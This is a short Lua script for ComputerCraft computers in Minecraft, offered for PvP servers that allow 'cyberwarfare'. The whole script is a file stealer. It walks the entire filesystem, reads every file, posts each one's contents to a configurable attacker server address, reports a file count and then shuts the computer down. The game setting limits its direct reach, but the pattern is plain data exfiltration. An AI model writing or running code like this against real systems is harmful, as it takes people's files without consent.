--This project is under the GPLv3 license
--https://github.com/morgatronday1234

--Warning! This was made for a PvP server where cyberwarfare was allowed! Your particualar server may not allow this, Be warned!
--Also, I wouldn't recommend this, Since instead of creating one big table of files, It sends them one-by-one waiting for the request to yeild. This is slow.
local blacklist = {"rom"} 
local address = "[Server Address here]"
local count = 0


local function listFiles(path) 
  for _, v in pairs(blacklist) do 
   if (path == v) then 
   return false 
  end 
 end 

 
 for _, item in ipairs(fs.list(path)) do 
  local fullPath = fs.combine(path, item) 
   
  if not (fs.isDir(fullPath)) then
   local file = fs.open(fullPath, "r")
   local data = file.readAll()
   file.close()
   http.post(address, textutils.serialiseJSON({
    [fullPath] = tostring(data)
   }))
   count = count+1
  end
   
  if (fs.isDir(fullPath)) then 
   listFiles(fullPath) 
  end 
 end 
end

listFiles("/")
http.post(address, textutils.serialiseJSON({["File-Count"]=count}))
print("Done")
os.shutdown()

